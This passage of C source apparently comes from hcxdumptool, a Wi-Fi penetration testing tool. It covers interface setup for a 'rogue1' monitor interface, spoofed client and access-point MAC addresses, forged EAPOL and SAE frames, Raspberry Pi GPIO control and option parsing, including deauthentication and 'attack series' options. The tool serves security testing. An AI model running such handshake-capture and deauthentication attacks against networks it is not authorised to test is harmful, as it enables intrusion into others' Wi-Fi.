if(nl_set_reregdomain() == false) return false;
if(nl_get_protocol_features() != 1) return false;
if((interfacelist = (interface_t*)calloc(INTERFACE_MAX, INTERFACE_SIZE)) == NULL) return false;
if((ifc = nl_get_interfacelist(interfacelist)) == 0)
	{
	free(interfacelist);
	return false;
	}
for(c = 0; c < ifc; c++)
	{
	if((interfacelist + c)->ifindex == ifidx)
		{
		interfaceakt.ifindex = (interfacelist + c)->ifindex;
		interfaceakt.wiphy = (interfacelist + c)->wiphy;
		memcpy(interfaceakt.vimac, (interfacelist + c)->vimac, ETH_ALEN);
		memcpy(interfaceakt.ifnam, (interfacelist + c)->ifnam, (interfacelist + c)->ifnamlen);
		if((interfacelist + c)->modeakt != MODE_MONITOR)
			{
			if(rt_set_interface_updown(IFF_DOWN) == false)
				{
				free(interfacelist);
				return false;
				}
			if(nl_set_monitormode(amflag) == false)
				{
				free(interfacelist);
				return false;
				}
			if(rt_set_interface_updown(IFF_UP) == false)
				{
				free(interfacelist);
				return false;
				}
			}
		for(c = 0; c < INTERFACE_MAX; c++) memset((interfacelist + c), 0, INTERFACE_SIZE);
		if(rt_get_interface(interfacelist, interfaceakt.ifnam) == false)
			{
			free(interfacelist);
			return false;
			}
		if(interfacelist->flags != IFF_UP)
			{
			free(interfacelist);
			return false;
			}
		memcpy(interfaceakt.hwmac, interfacelist->hwmac, ETH_ALEN);
		free(interfacelist);
		fprintf(stdout, "using phy: %u ifindex: %u ifname: %s\n", interfaceakt.wiphy, interfaceakt.ifindex, interfaceakt.ifnam);
		return true;
		}
	}
if(interfacelist != NULL) free(interfacelist);
return false;
}
/*===========================================================================*/
static bool init_interface_rogue1(void)
{
static size_t ifc;
static size_t c;
static interface_t *interfacelist; 
static char *rogue1 = "rogue1";

if(open_socket_nl() == false) return false;
if(open_socket_rt() == false) return false;
if(nl_get_familyid() == false) return false;
if(nl_set_reregdomain() == false) return false;
if(nl_get_protocol_features() != 1) return false;
if((interfacelist = (interface_t*)calloc(INTERFACE_MAX, INTERFACE_SIZE)) == NULL) return false;
if((ifc = nl_get_interfacelist(interfacelist)) != 0)
	{
	for(c = 0; c < ifc; c++)
		{
		fprintf(stdout, "removing phy: %2u ifindex: %2u ifname: %.*s\n", (interfacelist + c)->wiphy, (interfacelist + c)->ifindex, (int)(interfacelist + c)->ifnamlen, (interfacelist + c)->ifnam);
		if(nl_del_interface((interfacelist + c)->ifindex) == false)
			{
			free(interfacelist);
			return false;
			}
		}
	}
for(c = 0; c < INTERFACE_MAX; c++) memset((interfacelist + c), 0, INTERFACE_SIZE);
if((ifc = nl_get_wiphylist(interfacelist)) == 0)
	{
	free(interfacelist);
	return false;
	}
qsort(interfacelist, ifc, INTERFACE_SIZE, sort_interface_by_mode);
if(nl_add_interface((interfacelist)->wiphy, rogue1) == false) return false;
for(c = 0; c < INTERFACE_MAX; c++) memset((interfacelist + c), 0, INTERFACE_SIZE);
if((ifc = nl_get_interfacelist(interfacelist)) == 0)
	{
	free(interfacelist);
	return false;
	}
if(interfacelist->modeakt != MODE_MONITOR)
	{
	free(interfacelist);
	return false;
	}
interfaceakt.ifindex = interfacelist->ifindex;
interfaceakt.wiphy = interfacelist->wiphy;
memcpy(interfaceakt.vimac, interfacelist->vimac, ETH_ALEN);
memcpy(interfaceakt.ifnam, rogue1, strlen(rogue1));
if(rt_set_interfacemac() == false)
	{
	free(interfacelist);
	return false;
	}
if(rt_set_interface_updown(IFF_UP) == false)
	{
	free(interfacelist);
	return false;
	}
if(rt_get_interface(interfacelist, rogue1) == false)
	{
	free(interfacelist);
	return false;
	}
if(interfacelist->flags != IFF_UP)
	{
	free(interfacelist);
	return false;
	}
memcpy(interfaceakt.hwmac, interfacelist->hwmac, ETH_ALEN);
if(interfacelist != NULL) free(interfacelist);
fprintf(stdout, "using phy: %u ifindex: %u ifname: %s\n", interfaceakt.wiphy, interfaceakt.ifindex, interfaceakt.ifnam);
return true;
}
/*===========================================================================*/
static u16 frequency_to_channel(u32 frequency)
{
if(frequency == 2484) return 14;
else if(frequency < 2484) return (frequency - 2407) / 5;
else if(frequency >= 4910 && frequency <= 4980) return (frequency - 4000) / 5;
else if(frequency < 5925) return (frequency - 5000) / 5;
else if(frequency == 5935) return 2;
else if(frequency <= 45000) return (frequency - 5950) / 5;
else if(frequency >= 58320 && frequency <= 70200) return (frequency - 56160) / 2160;
else return 0;
}
/*---------------------------------------------------------------------------*/
static u32 channel_to_frequency(u16 channel, char band)
{
if(channel <= 0) return 0;
switch(band)
	{
	case 'a':
	if(channel == 14) return 2484;
	else if (channel < 14) return 2407 + (channel * 5);
	break;

	case 'b':
	if(channel >= 182 && channel <= 196) return 4000 + (channel * 5);
	else return 5000 + channel * 5;
	break;

	#if(LINUX_VERSION_CODE >= KERNEL_VERSION(5, 10, 0))
	case 'c':
	if(channel == 2) return 5935;
	if(channel <= 233) return 5950 + (channel * 5);
	break;

	case 'd':
	if(channel < 7) return 56160 + (channel * 2160);
	break;

	case 'e':
	return 902000 + (channel * 500);
	#endif
	}
return 0;
}
/*---------------------------------------------------------------------------*/
static void init_scanlist(char *scanlist)
{
static char *sres = NULL;
static char *spos = NULL;
static char *band = NULL;
static size_t c;
static u32 sval = 0;
static u32 frequency = 0;

fi = 0;
sres = scanlist;
while((spos = strsep(&sres, ",")) != NULL)
	{
	frequency = 0;
	sval = strtoul(spos, &band, 10);
	if(*band != '\0') frequency = channel_to_frequency(sval, band[0]);
	else frequency = sval;
	for(c = 0; c < ENTRIES(frequencies); c++)
		{
		if(frequency == frequencies[c])
			{
			(frequencylist + fi)->channel = frequency_to_channel(frequency);
			(frequencylist + fi)->frequency = frequency;
			fi++;
			if(fi > (FREQUENCYLIST_MAX - 2)) return;
			break;
			}
		}
	}
return;
}
/*===========================================================================*/
static bool open_dumpfile(void)
{
static struct timespec tsakt = { 0 };
static struct stat statinfo;
static char dumpname[PATH_MAX];

clock_gettime(CLOCK_REALTIME, &tsakt);
snprintf(dumpname, PATH_MAX, "%lld.pcapng", (long long int)tsakt.tv_sec);
while(stat(dumpname, &statinfo) == 0)
	{
	tsakt.tv_sec += 1;
	snprintf(dumpname, PATH_MAX, "%lld.pcapng", (long long int)tsakt.tv_sec);
	}
if((fd_pcapng = open(dumpname, O_WRONLY | O_TRUNC | O_CREAT, 0666)) < 0) return false;
if(writeshb() == false) return false;
if(writeidb() == false) return false;
if(writecb() == false) return false;
return true;
}
/*===========================================================================*/
static bool init_values(void)
{
static struct timespec tsakt;
static size_t i;

packetptr = &epb[EPB_SIZE];
clock_gettime(CLOCK_REALTIME, &tsakt);
seed += (unsigned int) tsakt.tv_nsec & 0xffffffff;
srand(seed);
ouiclrg = (vendorclientrg[rand() % ((VENDORCLIENTRG_SIZE / sizeof(int)))]) &0xffffff;
nicclrg = rand() & 0xffffff;
macclrg[5] = nicclrg & 0xff;
macclrg[4] = (nicclrg >> 8) & 0xff;
macclrg[3] = (nicclrg >> 16) & 0xff;
macclrg[2] = ouiclrg & 0xff;
macclrg[1] = (ouiclrg >> 8) & 0xff;
macclrg[0] = (ouiclrg >> 16) & 0xff;
memcpy(&tx_proberequest[22], macclrg, ETH_ALEN);
macclsaerg[5] = (nicclrg + 1) & 0xff;
macclsaerg[4] = (nicclrg >> 8) & 0xff;
macclsaerg[3] = (nicclrg >> 16) & 0xff;
macclsaerg[2] = ouiclrg & 0xff;
macclsaerg[1] = (ouiclrg >> 8) & 0xff;
macclsaerg[0] = (ouiclrg >> 16) & 0xff;

ouiaprg = (vendoraprg[rand() % ((VENDORAPRG_SIZE / sizeof(int)))]) &0xffffff;
nicaprg = rand() & 0xffffff;
macaprg[5] = nicaprg & 0xff;
macaprg[4] = (nicaprg >> 8) & 0xff;
macaprg[3] = (nicaprg >> 16) & 0xff;
macaprg[2] = ouiaprg & 0xff;
macaprg[1] = (ouiaprg >> 8) & 0xff;
macaprg[0] = (ouiaprg >> 16) & 0xff;

replaycountrg = (rand() % 0xfff) + 0xf000;
tx_eapolm1_wpa1[EAPOLM1_OFFSET + 60] = replaycountrg & 0xff;
tx_eapolm1_wpa1[EAPOLM1_OFFSET + 59] = (replaycountrg >> 8) & 0xff;
tx_eapolm1_wpa2[EAPOLM1_OFFSET + 60] = replaycountrg & 0xff;
tx_eapolm1_wpa2[EAPOLM1_OFFSET + 59] = (replaycountrg >> 8) & 0xff;

for(i = 0; i < 32; i++)
	{
	anoncerg[i] = rand() % 0xff;
	snoncerg[i] = rand() % 0xff;
	}
memcpy(&tx_eapolm1_wpa1[EAPOLM1_OFFSET + 61], anoncerg, 32);
memcpy(&tx_eapolm1_wpa2[EAPOLM1_OFFSET + 61], anoncerg, 32);
memcpy(&tx_eapolm1_wpa2v3[EAPOLM1_OFFSET + 61], anoncerg, 32);

for(i = 0; i < AUTHENTICATION_SAE_RND_BYTE_SIZE; i++) tx_authenticationsaerequest[AUTHENTICATION_SAE_RND_BYTE_POS + i] = rand() % 0xff;

if((frequencylist = (frequencylist_t*)calloc(FREQUENCYLIST_MAX, FREQUENCYLIST_SIZE)) == NULL) return false;

if((essidl = (essidl_t*)calloc(ESSIDL_MAX, ESSIDL_SIZE)) == NULL) return false;
for(i = 0; i < ESSIDL_MAX; i++)
	{
	if(((essidl + i)->ed = (ed_t*)calloc(1, ED_SIZE)) == NULL) return false;
	}

if((bssidl = (bssidl_t*)calloc(BSSIDL_MAX, BSSIDL_SIZE)) == NULL) return false;
for(i = 0; i < BSSIDL_MAX; i++)
	{
	if(((bssidl + i)->bd = (bd_t*)calloc(1, BD_SIZE)) == NULL) return false;
	}

for(i = 0; i < (sizeof(preinitessid) / sizeof(char*)); i++)
	{
	(essidl + i)->sec = tsakt.tv_sec - i;
	(essidl + i)->ed->len = (u8)strlen(preinitessid[i]);
	memcpy((essidl + i)->ed->essid, preinitessid[i], (essidl + i)->ed->len);
	(essidl + i)->ed->mac[5] = nicaprg & 0xff;
	(essidl + i)->ed->mac[4] = (nicaprg >> 8) & 0xff;
	(essidl + i)->ed->mac[3] = (nicaprg >> 16) & 0xff;
	(essidl + i)->ed->mac[2] = ouiaprg & 0xff;
	(essidl + i)->ed->mac[1] = (ouiaprg >> 8) & 0xff;
	(essidl + i)->ed->mac[0] = (ouiaprg >> 16) & 0xff;
	nicaprg++;
	}
return true;
}
/*===========================================================================*/
/* RASPBERRY PI */
static bool init_rpi(void)
{
static FILE *modinfo = NULL;
static FILE *procinfo = NULL;
static int fd_devinfo = 0;
static int len = 0;
static unsigned int gpioperibase = 0;
static char linein[RASPBERRY_INFO] = { 0 };

gpio_map = MAP_FAILED;
if((modinfo = fopen("/proc/device-tree/model", "r")) == NULL) return false;
len = fgetline(modinfo, RASPBERRY_INFO, linein);
fclose(modinfo);
if(len < RPINAME_SIZE) return false;
if(memcmp(rpiname, linein, RPINAME_SIZE) != 0) return false;
if((procinfo = fopen("/proc/cpuinfo", "r")) != NULL)
	{
	while(1)
		{
		if((len = fgetline(procinfo, RASPBERRY_INFO, linein)) == -1) break;
		if(len > 8)
			{
			if(strstr(linein, "Serial") != NULL) seed += strtoul(&linein[len - 6], NULL, 16);
			}
		}
	fclose(procinfo);
	}
if((fd_devinfo = open("/dev/gpiomem", O_RDWR | O_SYNC)) > 0)
	{
	gpio_map = mmap(NULL, RPI_BLOCK_SIZE, PROT_READ|PROT_WRITE, MAP_SHARED, fd_devinfo, gpioperibase);
	close(fd_devinfo);
	}
else
	{
	if((procinfo = fopen("/proc/iomem", "r")) != NULL)
		{
		while(1)
			{
			if((len = fgetline(procinfo, RASPBERRY_INFO, linein)) == -1) break;
			if(strstr(linein, ".gpio") != NULL)
				{
				if(linein[8] != '-') break;
					{
					linein[8] = 0;
					gpioperibase = strtoul(linein, NULL, 16);
					if(gpioperibase != 0)
						{
						if((fd_devinfo = open("/dev/mem", O_RDWR | O_SYNC)) > 0)
							{
							gpio_map = mmap(NULL, RPI_BLOCK_SIZE, PROT_READ|PROT_WRITE, MAP_SHARED, fd_devinfo, gpioperibase);
							close(fd_devinfo);
							}
						}
					break;
					}
				}
			}
		fclose(procinfo);
		}
	}
if(gpio_map == MAP_FAILED)
	{
	fprintf(stdout, "failed to map GPIO memory\n");
	return false;
	}
gpio = (volatile unsigned *)gpio_map;
INP_GPIO(GPIO_LED);
OUT_GPIO(GPIO_LED);
INP_GPIO(GPIO_BUTTON);
return true;
}
/*===========================================================================*/
__attribute__ ((noreturn))
static inline void version(char *eigenname)
{
fprintf(stdout, "%s %s (C) %s ZeroBeat\n", eigenname, VERSION_TAG, VERSION_YEAR);
exit(EXIT_SUCCESS);
}
/*---------------------------------------------------------------------------*/
__attribute__ ((noreturn))
static inline void usage(char *eigenname)
{
fprintf(stdout, "%s %s  (C) %s ZeroBeat\n"
	"usage: %s <options>\n\n"
	"most common options:\n"
	"--------------------\n"
	"-p <phy index> : use this physical interface\n"
	"-i <if index>  : use this monitor interface\n"
	"-n <if name>   : use this monitor interface\n"
	"-b <file>      : input Berkeley Packet Filter (BPF) code file in tcpdump decimal numbers format\n"
	"-m <phy index> : set monitor mode\n"
	"-M <if index>  : set monitor mode\n"
	"-A             : set monitor mode active\n"
	"-s <seconds>   : stay time on channel in seconds\n"
	"-t <minutes>   : TOT time in minutes\n"
	"-T <event>     : exit on TOT\n"
	"                  reboot\n"
	"                  poweroff\n"
	"-w <minutes>   : watchdog time out in minutes\n"
	"-W <event>     : exit on watchdog\n"
	"                  reboot\n"
	"                  poweroff\n"
	"-E <event>     : exit on ERROR\n"
	"                  reboot\n"
	"                  poweroff\n"
	"-I <event>     : exit on init ERROR\n"
	"                  reboot\n"
	"                  poweroff\n"
	"-l <seconds>   : status LED interval\n"
	"-f <digit>     : frequency or channel & band\n"
	"-e <file>      : ESSID list\n"
	"-D             : disable DEAUTHENTICATION, DISASSOCIATION and AUTHENTICATIONREQUEST\n"
	"-G <digits>    : wait n BEACON counts before starting a new attack series\n"
	"-S             : show very limited realtime display\n"
	"-d             : daemonize\n"
	"                  to terminate %s send SIGTERM to its PID\n"
	"                  or press push button (modified Raspberry Pi)\n"
	"-m <phy index> : set monitor mode\n"
	"-M <if index>  : set monitor mode\n"
	"-L             : show interface list\n"
	"                  PHYINDEX IFINDEX IFTYPE VIFMAC IFNAME\n" 
	"                   IFTYPE:\n"
	"                    0 = UNSPECIFIED\n"
	"                    1 = ADHOC\n"
	"                    2 = STATION\n"
	"                    3 = AP\n"
	"                    5 = WDS\n"
	"                    6 = MONITOR\n"
	"                    7 = MESH_POINT\n"
	"                   10 = P2P_DEVICE\n"
	"-h             : show help\n"
	"-v             : show version\n"
	"\n",
	eigenname, VERSION_TAG, VERSION_YEAR, eigenname, eigenname);
fprintf(stdout, "less common options:\n--------------------\n"
	"--help        : show help\n"
	"--version     : show version\n\n");
exit(EXIT_SUCCESS);
}
/*---------------------------------------------------------------------------*/
__attribute__ ((noreturn))
static inline void usageerror(char *eigenname)
{
fprintf(stdout, "%s %s (C) %s by ZeroBeat\n"
	"This is a penetration testing tool!\n"
	"It is made to detect vulnerabilities in your NETWORK mercilessly!\n"
	"\n"
	"usage:\n"
	" $ %s -h for an overview of all options\n"
	" $ %s --help for an example and trouble shooting\n",
	 eigenname, VERSION_TAG, VERSION_YEAR, eigenname, eigenname);
exit(EXIT_FAILURE);
}
/*===========================================================================*/
int main(int argc, char *argv[])
{
static int auswahl = -1;
static int index = 0;

static struct timespec slp = { 0 }; 
static u32 phyidx = 0;
static u32 ifidx = 0;

static bool daemonflag = false;
static bool showiflistflag = false;
static bool rogue1flag = true;
static bool phyidxflag = false;
static bool ifidxflag = false;
static bool phyidxmonflag = false;
static bool ifidxmonflag = false;
static bool activemonitormodeflag = false;

static bool rpi = false;
static char *bpfname = NULL;
static char *scanlist = NULL;
static char *exitwatchdog = NULL;
static char *exittot = NULL;
static char *exiterror = NULL;
static char *exitiniterror = NULL;
static char *essidlistname = NULL;

static const char *short_options = "p:i:n:N:b:s:t:T:w:W:E:I:l:f:e:m:G:M:ADSdLhv";
static const struct option long_options[] =
{
	{"version",			no_argument,		NULL,	HCX_VERSION},
	{"help",			no_argument,		NULL,	HCX_HELP},
	{NULL,				0,			NULL,	0}
};
optind = 1;
optopt = 0;
while((auswahl = getopt_long(argc, argv, short_options, long_options, &index)) != -1)
	{
	switch (auswahl)
		{
		case HCX_PHY_IDX:
		phyidx = strtol(optarg, NULL, 10);
		phyidxflag = true;
		rogue1flag = false;
		break;

		case HCX_IF_IDX:
		ifidx = strtol(optarg, NULL, 10);
		ifidxflag = true;
		rogue1flag = false;
		break;

		case HCX_IF_NAME:
		if((ifidx = if_nametoindex(optarg)) == 0)
			{
			fprintf(stdout, "failed to get ifindex\n");
			exit(EXIT_FAILURE);
			}
		ifidxflag = true;
		rogue1flag = false;
		break;

		case HCX_ACTIVE_MONITOR:
		activemonitormodeflag = true;
		break;

		case HCX_BPF:
		bpfname = optarg;
		break;

		case HCX_STAY_TIME:
		timer1_vsec = strtol(optarg, NULL, 10);
		timer1_isec = strtol(optarg, NULL, 10);
		break;

		case HCX_WATCHDOG:
		timer2_vsec = strtol(optarg, NULL, 10) * 60;
		timer2_isec = strtol(optarg, NULL, 10) * 60;
		break;

		case HCX_EXIT_WATCHDOG:
		exitwatchdog = optarg;
		break;

		case HCX_TOT:
		timer3_vsec = strtoll(optarg, NULL, 10) * 60;
		timer3_isec = strtoll(optarg, NULL, 10) * 60;
		break;

		case HCX_EXIT_TOT:
		exittot = optarg;
		break;

		case HCX_EXIT_ERROR:
		exiterror = optarg;
		break;

		case HCX_EXIT_INIT_ERROR:
		exitiniterror = optarg;
		break;

		case HCX_LED:
		timer4_vsec = strtol(optarg, NULL, 10);
		timer4_isec = strtol(optarg, NULL, 10);
		break;

		case HCX_FREQUENCY:
		scanlist = optarg;
		break;

		case HCX_ESSID_LIST:
		essidlistname = optarg;
		break;

		case HCX_DISABLE_DE_AUTH:
		deauthflag = true;
		break;

		case HCX_RDS:
		rdsflag = true;
		break;

		case HCX_DAEMON:
		daemonflag = true;
		break;

		case HCX_SET_PHY_MON:
		phyidx = strtol(optarg, NULL, 10);
		phyidxmonflag = true;
		break;

		case HCX_SET_IF_MON:
		ifidx = strtol(optarg, NULL, 10);
		ifidxmonflag = true;
		break;

		case HCX_SET_IF_NAME_MON:
		if((ifidx = if_nametoindex(optarg)) == 0)
			{
			fprintf(stdout, "failed to get interface index\n");
			exit(EXIT_FAILURE);
			}
		ifidxmonflag = true;
		break;

		case HCX_MOD_INTERVAL:
		modinterval = strtol(optarg, NULL, 10);
		break;

		case HCX_IF_LIST:
		showiflistflag = true;
		break;

		case HCX_HELP:
		usage(basename(argv[0]));
		break;

		case HCX_VERSION:
		version(basename(argv[0]));
		break;

		case '?':
		usageerror(basename(argv[0]));
		break;

		default:
		usageerror(basename(argv[0]));
		}
	}
if(showiflistflag == true)
	{
	if(showinterfacelist() == false)
		{
		fprintf(stdout, "failed to get interface list\n");
		goto byebye;
		}
	if(fd_socket_nl != 0) close(fd_socket_nl);
	if(fd_socket_rt != 0) close(fd_socket_rt);
	exit(EXIT_SUCCESS);
	}
if((uid = getuid()) != 0)
	{
	fprintf(stdout, "%s must be run as root\n", basename(argv[0]));
	return EXIT_FAILURE;
	}
if(phyidxmonflag == true)
	{
	pid = getpid();
	if(use_phyidx(phyidx, activemonitormodeflag) == false)
		{
		fprintf(stdout, "initialization of Interface failed\n");
		eventflag |= EVENT_INIT_ERROR;
		goto byebye;
		}
	if(fd_socket_nl != 0) close(fd_socket_nl);
	if(fd_socket_rt != 0) close(fd_socket_rt);
	exit(EXIT_SUCCESS);
	}
if(ifidxmonflag == true)
	{
	pid = getpid();
	if(use_ifidx(ifidx, activemonitormodeflag) == false)
		{
		fprintf(stdout, "initialization of Interface failed\n");
		eventflag |= EVENT_INIT_ERROR;
		goto byebye;
		}
	if(fd_socket_nl != 0) close(fd_socket_nl);
	if(fd_socket_rt != 0) close(fd_socket_rt);
	exit(EXIT_SUCCESS);
	}
if((rpi = init_rpi()) == true)
	{
	set_ftc();
	sync();
	if(GET_GPIO(GPIO_BUTTON) > 0)
		{
		GPIO_SET = 1 << GPIO_LED;
		return EXIT_SUCCESS;
		}
	if(chdir("/home/dumpfiles/") != 0)
		{
		eventflag |= EVENT_INIT_ERROR;
		goto byebye;
		}
	}
else fprintf(stdout, "Raspberry Pi not detected\n");

if(daemonflag == true)
	{
	if((pid = fork()) < 0)
		{
		fprintf(stdout, "failed to daemonize %s\n", basename(argv[0]));
		return EXIT_FAILURE;
		}
	if(pid > 0)
		{
		fprintf(stdout, "daemonize %s (pid: %d)\n", basename(argv[0]), pid);
		return EXIT_SUCCESS;
		}
	if((sid = setsid()) < 0)
		{
		fprintf(stdout, "failed to daemonize %s\n", basename(argv[0]));
		return EXIT_FAILURE;
		}
	close(STDIN_FILENO);
	close(STDOUT_FILENO);
	close(STDERR_FILENO);
	}
else pid = getpid();
umask(0);
if(init_signal_handler() == false)
	{
	fprintf(stdout, "failed to initialize signal handler\n");
	goto byebye;
	}
fprintf(stdout, "init signal handle done\n");
if(init_values() == false)
	{
	fprintf(stdout, "initialization of lists and values failed\n");
	eventflag |= EVENT_INIT_ERROR;
	goto byebye;
	}
fprintf(stdout, "init of lists and values done\n");
if(scanlist != NULL) init_scanlist(scanlist);
if(fi == 0)
	{
	frequencylist->frequency = 2412;
	frequencylist->channel = 1;
	(frequencylist + 1)->frequency = 2437;
	(frequencylist + 1)->channel = 6;
	(frequencylist + 2)->frequency = 2462;
	(frequencylist + 2)->channel = 11;
	fi = 3;
	}
if(fi == 1)
	{
	timer1_vsec = 0;
	timer1_vnsec = 0;
	timer1_isec = 0;
	timer1_insec = 0;
	}
fprintf(stdout, "init scanlist done\n");
if(essidlistname != NULL) read_essidlist(essidlistname); 
fprintf(stdout, "init essidlist done\nwaiting 10 seconds for interface to be ready\n");
slp.tv_sec = 10;
if(nanosleep(&slp, NULL) == -1) 
	{
	fprintf(stdout, "nanosleep failed\n");
	eventflag |= EVENT_INIT_ERROR;
	goto byebye;
	}

if(rogue1flag == true)
	{
	if(init_interface_rogue1() == false)
		{
		fprintf(stdout, "initialization of Interface failed\n");
		eventflag |= EVENT_INIT_ERROR;
		goto byebye;
		}
	}

if(phyidxflag == true)
	{
	if(use_phyidx(phyidx, activemonitormodeflag) == false)
		{
		fprintf(stdout, "initialization of Interface failed\n");
		eventflag |= EVENT_INIT_ERROR;
		goto byebye;
		}
	}

if(ifidxflag == true)
	{
	if(use_ifidx(ifidx, activemonitormodeflag) == false)
		{
		fprintf(stdout, "initialization of Interface failed\n");
		eventflag |= EVENT_INIT_ERROR;
		goto byebye;
		}
	}

fprintf(stdout, "init interface done\n");
if(init_raw_sockets(bpfname) == false)
	{
	fprintf(stdout, "initialization of raw packet sockets failed\n");
	eventflag |= EVENT_INIT_ERROR;
	goto byebye;
	}
fprintf(stdout, "init sockets done\n");

if(init_timer(rpi) == false)
	{
	fprintf(stdout, "initialization of timer failed\n");
	eventflag |= EVENT_INIT_ERROR;
	goto byebye;
	}
fprintf(stdout, "init timer done\n");

if(open_dumpfile() == false)
	{
	fprintf(stdout, "failed to open hcxpcap file\n");
	eventflag |= EVENT_INIT_ERROR;
	}
fprintf(stdout, "open dumpfile done\n");

if(rdsflag == true) fprintf(stdout, "\nEAPOL| MAC_CLIENT |   MAC_AP\n-----+------------+------------\n");

if(scanloop(rpi) == false)
	{
	fprintf(stdout, "scan loop error\n");
	eventflag |= EVENT_SCANLOOP_ERROR;
	}

byebye:
deinit_all();
fprintf(stdout, "\n"
		"packets captured..: %u\n"
		"packets dropped...: %u\n"
		"eventflag:........: %04" PRIx16 "\n"
		"\n",
		lStats.tp_packets, lStats.tp_drops, eventflag);

if(rpi == true)
	{
	save_ftc();
	sync();
	if((eventflag & EVENT_GPIO_BUTTON) == EVENT_GPIO_BUTTON)
		{
		if(reboot(RB_POWER_OFF) == -1) fprintf(stdout, "failed to power off\n");
		}
	}
sync();
if((eventflag & EVENT_SIGUSR1) == EVENT_SIGUSR1) return EXIT_SUCCESS;
if((eventflag & EVENT_SIGUSR2) == EVENT_SIGUSR2) return EXIT_SUCCESS;
if((eventflag & EVENT_INIT_ERROR) == EVENT_INIT_ERROR)
	{
	if(exitiniterror != NULL)
		{
		if(exitiniterror[0] == 'p')
			{
			if(reboot(RB_POWER_OFF) == -1) fprintf(stdout, "failed to power off\n");
			}
		if(exitiniterror[0] == 'r')
			{
			if(reboot(RB_AUTOBOOT) == -1) fprintf(stdout, "failed to reboot\n");
			}
		}
	}

if((eventflag & EVENT_SCANLOOP_ERROR) == EVENT_SCANLOOP_ERROR)
	{
	if(exiterror != NULL)
		{
		if(exiterror[0] == 'p')
			{
			if(reboot(RB_POWER_OFF) == -1) fprintf(stdout, "failed to power off\n");
			}
		if(exiterror[0] == 'r')
			{
			if(reboot(RB_AUTOBOOT) == -1) fprintf(stdout, "failed to reboot\n");
			}
		}
	}

if((eventflag & EVENT_WATCHDOG) == EVENT_WATCHDOG)
	{
	if(exitwatchdog != NULL)
		{
		if(exitwatchdog[0] == 'p')
			{
			if(reboot(RB_POWER_OFF) == -1) fprintf(stdout, "failed to power off\n");
			}
		if(exitwatchdog[0] == 'r')
			{
			if(reboot(RB_AUTOBOOT) == -1) fprintf(stdout, "failed to reboot\n");
			}
		}
	}

if((eventflag & EVENT_TOT) == EVENT_TOT)
	{
	if(exittot != NULL)
		{
		if(exittot[0] == 'p')
			{
			if(reboot(RB_POWER_OFF) == -1) fprintf(stdout, "failed to power off\n");
			}
		if(exittot[0] == 'r')
			{
			if(reboot(RB_AUTOBOOT) == -1) fprintf(stdout, "failed to reboot\n");
			}
		}
	}
return EXIT_SUCCESS;
}
/*===========================================================================*/
